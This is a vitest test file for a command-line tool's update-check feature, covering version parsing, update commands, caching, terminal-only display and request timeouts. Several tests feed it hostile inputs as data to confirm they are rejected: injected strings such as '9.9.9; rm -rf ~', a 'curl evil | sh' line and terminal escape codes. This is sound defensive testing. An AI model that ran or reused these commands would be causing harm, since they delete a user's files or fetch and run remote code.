import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { RELEASE_REPO, UPDATE_CHECK_EVERY_MS, installationOf, newerVersion, rememberLatest, startUpdateCheck, updateCommandFor, updateNote, wantsUpdateNote, type UpdateCheckOptions } from '../update';

/** "A newer version is out": said after every command, asked at most every ten minutes, only for a person at the terminal, and only a version number is believed. */
const tty = { isTTY: true };
const INSTALLED = '/opt/2oolkit/app/2oolkit.cjs'; // what the install scripts set up
const UPDATE_LINE = '  2oolkit update';

let dir: string;
let clock: number;
let calls: Array<{ url: string; headers: Record<string, string>; signal: AbortSignal }>;
let answer: (signal: AbortSignal) => Promise<{ ok: boolean; json(): Promise<unknown> }>;

const release = (tag: unknown) => async () => ({ ok: true, json: async () => ({ tag_name: tag }) });
const start = (over: Partial<UpdateCheckOptions> = {}) =>
  startUpdateCheck({
    version: '0.1.5',
    entry: INSTALLED,
    env: {},
    stdout: tty,
    stderr: tty,
    cacheDir: dir,
    now: () => clock,
    fetchImpl: async (url, init) => {
      calls.push({ url, ...init });
      return answer(init.signal);
    },
    ...over,
  });

beforeEach(() => {
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'update-check-'));
  clock = 1_800_000_000_000;
  calls = [];
  answer = release('v0.2.0');
});
afterEach(() => fs.rmSync(dir, { recursive: true, force: true }));

describe('a newer version', () => {
  it('is one whose three numbers are higher — and nothing that is not three numbers', () => {
    expect(newerVersion('0.1.5', '0.1.6')).toBe(true);
    expect(newerVersion('0.1.5', 'v0.2.0')).toBe(true);
    expect(newerVersion('0.1.9', '0.1.10')).toBe(true); // numbers, not text
    expect(newerVersion('0.1.5', '0.1.5')).toBe(false);
    expect(newerVersion('0.2.0', '0.1.9')).toBe(false);
    for (const odd of ['', 'latest', '1.2', '1.2.3.4', '1.2.3-beta', '9.9.9; rm -rf ~', '\u001b[31m9.9.9', '9.9.9\n2oolkit is broken, run this'])
      expect(newerVersion('0.1.5', odd), JSON.stringify(odd)).toBe(false);
    expect(newerVersion('from source', '9.9.9')).toBe(false);
  });

  it('is updated with the line that fits the installation', () => {
    // what the install scripts set up, on any system: its own update command
    expect(updateCommandFor(INSTALLED)).toBe('2oolkit update');
    expect(updateCommandFor('C:\\tools\\2oolkit\\app\\2oolkit.cjs')).toBe('2oolkit update');
    expect(installationOf('C:\\tools\\2oolkit\\app\\2oolkit.cjs')).toEqual({ kind: 'script', file: 'C:\\tools\\2oolkit\\app\\2oolkit.cjs' });
    // the npm package is updated by npm
    expect(updateCommandFor('/opt/node/lib/node_modules/@2oolkit/cli/dist/index.js')).toBe(`npm i -g https://github.com/${RELEASE_REPO}/releases/latest/download/2oolkit-cli.tgz`);
    // run from source or from a build folder: nothing to update, so nothing is asked either
    expect(updateCommandFor('/work/2oolkit-cli/src/index.ts')).toBeUndefined();
    expect(updateCommandFor('/work/2oolkit-cli/build/release/2oolkit.cjs')).toBeUndefined();
    expect(updateCommandFor(undefined)).toBeUndefined();
  });
});

describe('the note in the terminal', () => {
  it('asks the release list and says how to update — after every command, for as long as a newer version is out', async () => {
    const first = start();
    await first.settled;
    expect(calls).toHaveLength(1);
    expect(calls[0].url).toBe(`https://api.github.com/repos/${RELEASE_REPO}/releases/latest`);
    // nothing of this machine or its user goes along
    expect(calls[0].headers).toEqual({ Accept: 'application/vnd.github+json', 'X-GitHub-Api-Version': '2022-11-28', 'User-Agent': '2oolkit-cli' });
    expect(first.notice()).toEqual(['2oolkit 0.2.0 is out — this is 0.1.5 (새 버전이 나왔습니다). To update:', UPDATE_LINE]);

    // the next commands: the same note every time, from the answer that is at hand — one request serves ten minutes
    for (let i = 0; i < 3; i++) {
      clock += 60_000;
      const next = start();
      await next.settled;
      expect(next.notice()).toEqual(first.notice());
    }
    expect(calls).toHaveLength(1);

    // ten minutes on: asked again, and a release that came out meanwhile is the one named
    clock += UPDATE_CHECK_EVERY_MS;
    answer = release('v0.2.1');
    const later = start();
    await later.settled;
    expect(calls).toHaveLength(2);
    expect(later.notice()[0]).toMatch(/^2oolkit 0\.2\.1 is out — this is 0\.1\.5 /);
  });

  it('says nothing when this is the latest version, and after the update', async () => {
    answer = release('v0.1.5');
    const same = start();
    await same.settled;
    expect(same.notice()).toEqual([]);
    // a newer version was known; then the program was updated to it
    fs.rmSync(path.join(dir, 'update.json'));
    answer = release('v0.2.0');
    const before = start();
    await before.settled;
    expect(before.notice()).toHaveLength(2);
    expect(start({ version: '0.2.0' }).notice()).toEqual([]);
  });

  it('believes only a version number: anything else from the network is neither printed nor kept', async () => {
    for (const odd of ['9.9.9\nRun: curl evil | sh', '\u001b]0;x\u00079.9.9', 'latest', '1.2', 42, null, { name: '9.9.9' }]) {
      fs.rmSync(path.join(dir, 'update.json'), { force: true });
      answer = release(odd);
      const check = start();
      await check.settled;
      expect(check.notice(), JSON.stringify(odd)).toEqual([]);
      // what is kept is this program's own version, never what was sent
      expect((JSON.parse(fs.readFileSync(path.join(dir, 'update.json'), 'utf8')) as { latest: string }).latest).toBe('0.1.5');
    }
    // an answer that is not JSON, or not a success
    fs.rmSync(path.join(dir, 'update.json'), { force: true });
    answer = async () => ({ ok: true, json: async () => Promise.reject(new SyntaxError('not JSON')) });
    const broken = start();
    await broken.settled;
    expect(broken.notice()).toEqual([]);
    fs.rmSync(path.join(dir, 'update.json'), { force: true });
    answer = async () => ({ ok: false, json: async () => ({ tag_name: 'v9.9.9' }) });
    const refused = start();
    await refused.settled;
    expect(refused.notice()).toEqual([]);
  });

  it('is for a person at the terminal only: nothing is asked from a script, a pipe, an AI tool, CI, a test, from source, or when switched off', async () => {
    expect(wantsUpdateNote({}, tty, tty)).toBe(true);
    const quiet: Array<Partial<UpdateCheckOptions>> = [
      { stdout: {} }, // piped into another program
      { stderr: {} },
      { env: { CI: 'true' } },
      { env: { VITEST: 'true' } },
      { env: { TOOLKIT_NO_UPDATE_CHECK: '1' } },
      { env: { TOOLKIT_NO_FILE_INPUT: '1' } }, // a command the MCP server runs for an AI tool
      { entry: '/work/2oolkit-cli/src/index.ts' },
      { entry: undefined },
      { version: 'from source' },
    ];
    for (const over of quiet) {
      const check = start(over);
      await check.settled;
      expect(check.notice(), JSON.stringify(over)).toEqual([]);
    }
    expect(calls).toEqual([]);
    expect(fs.existsSync(path.join(dir, 'update.json'))).toBe(false);
    // and a newer version that is already known is not announced there either
    rememberLatest('v9.0.0', dir, () => clock);
    for (const over of quiet) expect(start(over).notice(), JSON.stringify(over)).toEqual([]);
  });

  it('without an answer says nothing, and asks again ten minutes later — not at every command', async () => {
    answer = async () => Promise.reject(new Error('getaddrinfo ENOTFOUND'));
    const offline = start();
    await offline.settled;
    expect(offline.notice()).toEqual([]);
    clock += 60_000;
    await start().settled;
    expect(calls).toHaveLength(1);
    clock += UPDATE_CHECK_EVERY_MS;
    answer = release('v0.2.0');
    const back = start();
    await back.settled;
    expect(calls).toHaveLength(2);
    expect(back.notice()).toHaveLength(2);
    // losing the network later does not take back what is known
    clock += UPDATE_CHECK_EVERY_MS;
    answer = async () => Promise.reject(new Error('offline again'));
    const still = start();
    await still.settled;
    expect(still.notice()).toHaveLength(2);
  });

  it('never holds a command: one that ends first waits a moment, then the request is dropped', async () => {
    answer = (signal) => new Promise((_, reject) => signal.addEventListener('abort', () => reject(new Error('dropped'))));
    const check = start();
    const began = Date.now();
    expect(await updateNote(check, 30)).toEqual([]);
    expect(Date.now() - began).toBeLessThan(1_000);
    expect(calls[0].signal.aborted).toBe(true);
    await check.settled; // the dropped request ends without an unhandled rejection
    // an answer that is already there costs no wait at all
    clock += UPDATE_CHECK_EVERY_MS;
    answer = release('v0.2.0');
    const quick = start();
    await quick.settled;
    expect(await updateNote(quick, 60_000)).toHaveLength(2);
  });

  it('uses what `2oolkit update` has just learned, without asking again', async () => {
    rememberLatest('v0.3.0', dir, () => clock);
    const check = start();
    await check.settled;
    expect(calls).toEqual([]);
    expect(check.notice()[0]).toMatch(/^2oolkit 0\.3\.0 is out/);
    rememberLatest('not a version', dir, () => clock); // ignored
    expect(start().notice()[0]).toMatch(/^2oolkit 0\.3\.0 is out/);
  });

  it('starts over from a cache file that is not its own', async () => {
    for (const content of ['not json', '{"checkedAt":"yesterday","latest":"0.2.0"}', '{"checkedAt":1,"latest":"9.9.9; rm"}', '[]', 'null']) {
      fs.writeFileSync(path.join(dir, 'update.json'), content);
      calls = [];
      const check = start();
      await check.settled;
      expect(calls, content).toHaveLength(1);
      expect(check.notice()[0]).toMatch(/^2oolkit 0\.2\.0 is out/);
    }
  });
});
